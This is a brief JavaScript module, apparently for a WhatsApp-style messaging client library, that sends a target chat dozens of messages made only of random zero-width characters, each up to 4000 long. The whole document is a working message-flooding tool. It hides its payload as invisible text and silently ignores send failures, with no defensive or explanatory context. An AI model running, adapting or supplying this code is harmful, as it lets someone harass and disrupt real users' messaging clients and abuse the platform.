// emptyPacket - zero-width-only bodies, every length, no visible text
const rnd = n => Math.floor(Math.random() * n);
module.exports = async function emptyPacket(sock, jid, n = 60) {
  const zw = ['\u200B','\u200C','\u200D','\u2060','\uFEFF'];
  let sent = 0;
  for (let i = 0; i < n; i++) {
    let s = ''; const len = 1 + rnd(4000);
    for (let k = 0; k < len; k++) s += zw[rnd(zw.length)];
    try { await sock.sendMessage(jid, { text: s }); sent++; } catch {}
  }
  return { sent };
};
